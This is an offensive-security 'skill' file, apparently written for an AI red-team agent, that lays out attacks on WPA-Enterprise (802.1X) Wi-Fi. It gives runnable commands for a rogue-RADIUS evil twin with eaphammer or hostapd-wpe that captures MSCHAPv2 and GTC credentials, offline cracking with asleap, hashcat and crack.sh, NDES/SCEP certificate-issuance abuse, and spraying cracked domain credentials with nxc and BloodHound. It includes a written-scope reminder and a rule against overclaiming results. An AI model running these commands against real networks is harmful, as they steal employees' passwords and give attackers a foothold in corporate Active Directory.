---
name: offensive-wpa-enterprise
description: 'Attacks WPA/WPA2/WPA3-Enterprise (802.1X / EAP) Wi-Fi, where authentication is
  delegated to a RADIUS server (usually AD-backed) and there is no PSK to crack. Covers EAP
  method identification (PEAP-MSCHAPv2, EAP-TTLS, EAP-TLS, EAP-GTC, EAP-PWD, EAP-FAST), the
  primary attack — a rogue-RADIUS evil twin with eaphammer or hostapd-wpe that harvests the
  MSCHAPv2 challenge/response for offline cracking (hashcat -m 5500 / asleap, or crack.sh for
  guaranteed NetNTLMv1 recovery), GTC cleartext capture, EAP-TLS client-certificate theft
  paths (DPAPI, NDES/SCEP, AD CS ESC-class enrollment), supplicant validation bypass (missing
  CA/CN pinning, BYOD "Trust" prompts), and pivoting cracked domain creds into AD. Encodes the
  honesty gate: a rogue-AP association is not a credential — the cracked username:password is.
  Use for corporate Wi-Fi engagements where the network is 802.1X. Activates for eaphammer,
  hostapd-wpe, PEAP, MSCHAPv2, EAP-TLS, RADIUS, and hashcat -m 5500.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- WPA-Enterprise
- 802.1X
- EAP
- PEAP
- MSCHAPv2
- eaphammer
- rogue-RADIUS
- EAP-TLS
- ATT&CK-T1557
- ATT&CK-T1110.002
- ATT&CK-T1552.004
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1110.002
- T1552.004
- T1078
related_skills:
- offensive-wifi-recon
- offensive-evil-twin
- offensive-wpa3-sae
- offensive-deauth-disassoc
---
# Offensive: WPA-Enterprise (802.1X / EAP) Attacks

## When to Use

Use this skill when an in-scope network advertises **WPA-Enterprise** — AKM `00-0F-AC:1/:3`
(802.1X), typically an SSID like `CorpWiFi` backed by RADIUS/NPS and Active Directory. There
is **no PSK**. You attack the supplicant's *trust in the RADIUS server certificate*, the inner
EAP method's crypto, or the certificate-issuance path — and the payoff is usually a domain
credential, not just Wi-Fi access.

High-value targets: BYOD networks (users manually accept certs), Windows fleets deployed
without `ServerNames`/CA pinning in the wireless profile GPO, and any PEAP/TTLS-MSCHAPv2
deployment. EAP-TLS networks resist the wire attack entirely — pivot to cert theft or issuance
abuse instead.

**Authorization:** a rogue RADIUS/evil twin impersonates the corporate AP and captures real
employee credentials. This is high-impact and high-visibility — confirm the SSID, the rogue-AP
technique, and credential capture are all explicitly in written scope.

## Prerequisites

- A monitor-mode + injection adapter and (for the rogue AP) a second interface or dedicated radio.
- `eaphammer` (or `hostapd-wpe`), `hostapd`, `tshark`/`wireshark`, `hashcat`, `asleap`.
- The target ESSID/BSSID and EAP method (from `offensive-wifi-recon` + Step 1 below).
- For the AD pivot: `netexec` (nxc), `bloodhound-python`.

## The Credential Gate (read first — non-negotiable)

Grounding discipline: **an association is not a credential.** A rogue AP that a client
connected to proves the trust bypass worked; it does not, by itself, hand you a usable secret.

**NOT a result:**
- A client associating to your evil twin — proves the supplicant trusted your cert, nothing more.
- A captured MSCHAPv2 challenge/response — that is crackable material, not a password.
- An EAP-method identification — reconnaissance, not access.

**IS a result:**
- A cracked `DOMAIN\user:password` from the captured MSCHAPv2 (show the `hashcat`/`asleap` hit).
- A GTC cleartext password captured directly.
- A stolen client certificate + key that authenticates as the user (EAP-TLS).
- A domain credential validated against AD (`nxc` success).

If MSCHAPv2 is captured but never cracked, report "credential material captured, not
recovered" — do not claim domain access you cannot demonstrate.

## Workflow

### Step 1 — Identify the EAP method
```bash
sudo tshark -i wlan0mon -Y "eapol || eap" -V | grep -E "Type:|Identity"
# or capture and read the EAP-Request/Identity + Type in Wireshark:
sudo airodump-ng wlan0mon -c 6 --bssid AA:BB:CC:DD:EE:FF -w eapcap
```
| EAP Type | Name | Inner / attack |
|----------|------|----------------|
| 13 | EAP-TLS | Client + server certs — no wire crack; steal the cert |
| 21 | EAP-TTLS | MSCHAPv2 / PAP / GTC inside TLS — rogue RADIUS |
| 25 | PEAP | MSCHAPv2 (v0/MS) or GTC — the classic rogue-RADIUS target |
| 43 | EAP-FAST | MSCHAPv2 (PAC-protected) |
| 47 | EAP-PWD | Dragonblood-class side-channel research target |

### Step 2 — Stand up a rogue RADIUS / evil twin (PEAP/TTLS-MSCHAPv2)
```bash
eaphammer --cert-wizard                       # first run: self-signed RADIUS cert
eaphammer -i wlan0 \
  --essid CorpWiFi --bssid AA:BB:CC:DD:EE:FF \
  --auth wpa-eap --creds
# alternative engine:
#   hostapd-wpe hostapd-wpe.conf     (logs challenge/response to hostapd-wpe.log)
```
When a supplicant connects, eaphammer logs the identity + MSCHAPv2 challenge/response:
```
[*] Username: corp.local\jdoe
[*] Challenge: 1122334455667788
[*] Response:  aabbccddeeff0011...
```

### Step 3 — Crack the captured MSCHAPv2 offline
```bash
# asleap — purpose-built for MSCHAPv2 challenge/response
asleap -C 1122334455667788 -R aabbccddeeff0011... -W /usr/share/seclists/Passwords/rockyou.txt
# or hashcat mode 5500 (NetNTLMv1 / MSCHAPv2)
hashcat -m 5500 netntlm.txt rockyou.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule
```
The response is equivalent to NetNTLMv1 — for a guaranteed (paid) break, submit to `crack.sh`,
which brute-forces the DES keyspace in hours.

### Step 4 — GTC cleartext capture (when offered)
```bash
eaphammer -i wlan0 --essid CorpWiFi --auth wpa-eap --creds
# If the client negotiates EAP-GTC, the inner exchange is PLAINTEXT — the password is
# captured directly with no offline cracking (common in some Cisco environments).
```

### Step 5 — EAP-TLS: attack the certificate, not the wire
There is nothing to crack from EAP-TLS traffic — steal the client cert or abuse issuance:
```bash
# Windows user cert store (needs the DPAPI master key / user context):
#   %APPDATA%\Microsoft\SystemCertificates\My\Certificates\
# NDES/SCEP endpoint discovery + enroll with a weak/known challenge:
curl -I http://ndes.corp.local/certsrv/mscep/mscep.dll
sscep enroll -c ca.crt -k client.key -r request.csr \
  -u http://ndes.corp.local/certsrv/mscep/mscep.dll -l client.crt -E 3des -S sha1
```
For AD CS auto-enrollment with permissive template ACLs, this is an ESC1-class issuance abuse
— hand off to the Active Directory certificate chain.

### Step 6 — Inspect the deployed supplicant profile (why it works)
```xml
<!-- Windows wireless profile GPO: weak server validation = evil twin succeeds -->
<ServerValidation>
  <DisableUserPromptForServerValidation>true</DisableUserPromptForServerValidation>
  <ServerNames>radius.corp.local</ServerNames>       <!-- missing/wildcard => bypass -->
  <TrustedRootCA>...thumbprint...</TrustedRootCA>    <!-- absent => any cert accepted -->
</ServerValidation>
```
BYOD (iOS/macOS/Android) typically relies on the user tapping "Trust" the first time — which
they also do for your evil twin.

### Step 7 — Pivot the cracked credential into AD
```bash
nxc smb dc.corp.local -u jdoe -p 'Password123!' -d corp.local          # validate
nxc smb 10.0.0.0/24 -u jdoe -p 'Password123!' -d corp.local            # spray/reach
bloodhound-python -d corp.local -u jdoe -p 'Password123!' -ns dc.corp.local -c All
```

## EAP Method → Attack Reference

| EAP method | Wire-crackable? | Path |
|------------|-----------------|------|
| PEAP-MSCHAPv2 | Yes (challenge/response) | Rogue RADIUS → `-m 5500` / asleap / crack.sh |
| TTLS-MSCHAPv2 | Yes | Same as PEAP-MSCHAPv2 |
| EAP-GTC | Cleartext capture | Rogue RADIUS logs the password directly |
| EAP-TLS | No | Steal client cert (DPAPI), NDES/SCEP abuse, AD CS ESC1 |
| EAP-FAST | Conditional | MSCHAPv2 inside PAC — crackable if anonymous provisioning allowed |
| EAP-PWD | No (offline) | Dragonblood-class side channels only |

## Validation Gate (before reporting)

1. **What did you actually recover?** A cracked `DOMAIN\user:password`, a GTC cleartext
   password, or a usable stolen certificate — shown as a `hashcat`/`asleap` hit or a validated
   login. A mere association or an uncracked challenge is not a credential.
2. **What does the victim lose?** A domain credential is a full AD foothold (SMB, mailbox,
   lateral movement), far beyond Wi-Fi access. Quantify what the account reaches in scope.
3. **Reproducible in scope?** The rogue AP re-captures on the authorized SSID, the credential
   validates against AD (`nxc`), and a second operator can repeat the chain within scope.

## Key Concepts

| Term | Definition |
|------|-----------|
| **802.1X** | Port-based network access control; the AP relays EAP between supplicant and RADIUS |
| **RADIUS** | The auth server (NPS/FreeRADIUS) that terminates EAP — usually AD-backed |
| **PEAP** | Protected EAP — runs an inner method (usually MSCHAPv2) inside a server-cert TLS tunnel |
| **MSCHAPv2** | Challenge/response inner auth; equivalent to NetNTLMv1, crackable offline |
| **Server validation** | Supplicant check of the RADIUS cert's CA + CN — the control an evil twin defeats |
| **EAP-TLS** | Mutual-cert EAP; no wire-crackable secret — attack cert storage or issuance |

## Tools & Systems

- **eaphammer** — automated rogue AP + RADIUS, cert wizard, credential and GTC capture
- **hostapd-wpe** — the classic rogue-RADIUS patch to hostapd; logs MSCHAPv2 challenge/response
- **tshark / wireshark** — EAP method identification from the 802.1X exchange
- **hashcat -m 5500 / asleap** — offline MSCHAPv2 (NetNTLMv1) cracking
- **crack.sh** — guaranteed NetNTLMv1 DES break for the captured MSCHAPv2
- **sscep** — NDES/SCEP enrollment for EAP-TLS cert issuance abuse
- **netexec (nxc) / bloodhound-python** — validate and pivot the cracked credential into AD

## Common Pitfalls

- **Calling an association a credential.** The client trusting your cert proves the bypass;
  the credential is the cracked username:password.
- **Trying to crack EAP-TLS from the air.** There is no wire secret — steal the cert or abuse
  issuance instead.
- **Skipping EAP identification.** Firing eaphammer blind wastes the window; know whether it is
  MSCHAPv2 (crackable), GTC (cleartext), or TLS (cert theft) first.
- **Mismatched ESSID/BSSID.** Supplicants may refuse an AP whose SSID/BSSID drifts from the
  profile — clone it exactly.
- **Assuming the fleet is exploitable because one BYOD phone connected.** MDM-locked, CA-pinned
  Windows clients reject the rogue cert; test the actual in-scope devices.
- **Overstating impact.** An uncracked MSCHAPv2 is "material captured," not "domain
  compromised" — validate before you claim AD access.

## Related Skills & Chains

- **offensive-wifi-recon** — identifies the 802.1X AKM and ESSID/BSSID this attack targets.
- **offensive-evil-twin** — the rogue-AP/captive-portal mechanics the RADIUS attack builds on.
- **offensive-deauth-disassoc** — nudges enterprise clients to re-authenticate against your RADIUS.
- **offensive-wpa3-sae** — enterprise WPA3 (SAE + 802.1X) shifts the attack toward EAP relay and
  cert handling rather than the PSK.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research (s0lst1c3/eaphammer, hostapd-wpe, the MSCHAPv2/NetNTLMv1 crack.sh work) and RFC 3748
(EAP) / RFC 5216 (EAP-TLS).*
